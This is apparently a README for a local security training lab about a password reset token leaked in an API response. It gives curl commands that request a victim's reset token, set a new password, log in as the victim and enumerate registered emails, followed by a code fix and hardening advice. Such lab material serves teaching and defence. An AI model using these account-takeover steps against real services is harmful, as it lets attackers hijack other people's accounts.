# Lab #002 — Password Reset Token Leaked in API Response

**Bounty:** Undisclosed (Critical pentest finding)  
**Vulnerability:** Password Reset Token Disclosure — token returned in API response body  
**Severity:** Critical — full Account Takeover, zero victim interaction  
**Source writeup:** https://onsecurity.io/article/pentest-files-account-takeover-via-password-reset-token-disclosure/

---

## What happened

During a pentest, the security team found that `POST /api/auth/request-password-reset`
returned the plaintext reset token directly in the JSON response — a field called
`reset_token` that should only travel to the account owner's email inbox.

Any attacker who knows a victim's email address can:
1. Request a reset for the victim's account
2. Read the token from the API response
3. Set a new password on the victim's account
4. Log in as the victim

No phishing. No MITM. No victim interaction at all.

**Side-finding:** The endpoint also enables username enumeration. For registered emails,
the response includes `reset_token`. For unregistered emails, only the generic message
is returned. The difference reveals whether an account exists.

---

## Setup

```bash
docker compose up --build
```

App runs at **http://localhost:5021**

---

## Your credentials

```
Attacker session: Bearer attacker-session-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
Attacker email:   attacker@acmecorp.lab
Attacker ID:      1
Victim email:     victim@acmecorp.lab
Victim ID:        2
```

---

## Attack path

### Step 1 — Request a reset for the victim, steal the token

```bash
curl -s -X POST http://localhost:5021/api/auth/request-password-reset \
  -H "Content-Type: application/json" \
  -d '{"email": "victim@acmecorp.lab"}' | python3 -m json.tool
```

The response contains `reset_token`. Copy it.

### Step 2 — Set a new password

```bash
curl -s -X POST http://localhost:5021/api/auth/reset-password \
  -H "Content-Type: application/json" \
  -d '{
    "email":        "victim@acmecorp.lab",
    "token":        "<PASTE_TOKEN>",
    "new_password": "pwned123"
  }' | python3 -m json.tool
```

The response contains `session_token` for the victim's account. Copy it.

### Step 3 — Authenticate as the victim, capture the flag

```bash
curl -s http://localhost:5021/api/auth/me \
  -H "Authorization: Bearer <SESSION_TOKEN>" | python3 -m json.tool
```

The flag is in the `flag` field of the response.

---

## Bonus — Username Enumeration

```bash
# Registered email → reset_token present
curl -s -X POST http://localhost:5021/api/auth/request-password-reset \
  -H "Content-Type: application/json" \
  -d '{"email": "victim@acmecorp.lab"}'
# → {"message": "...", "reset_token": "..."}

# Unregistered email → no reset_token field
curl -s -X POST http://localhost:5021/api/auth/request-password-reset \
  -H "Content-Type: application/json" \
  -d '{"email": "nobody@acmecorp.lab"}'
# → {"message": "..."}
```

---

## The Fix

Remove `reset_token` from the API response. The token must only travel to the
user's email inbox — never appear in any HTTP response, log, or error message.

```python
# ✗ vulnerable
return jsonify({
    "message": "If that email is registered, a reset link has been sent.",
    "reset_token": token,   # ← DELETE THIS
})

# ✓ correct
return jsonify({
    "message": "If that email is registered, a reset link has been sent.",
})
```

Additional hardening:
- Short token TTL (15–30 minutes)
- Rate limit reset requests per email and IP
- One-time use tokens (already implemented in this lab)
- Invalidate all existing tokens on new password set

---

## Safety

Run locally only. Do not expose to the internet.
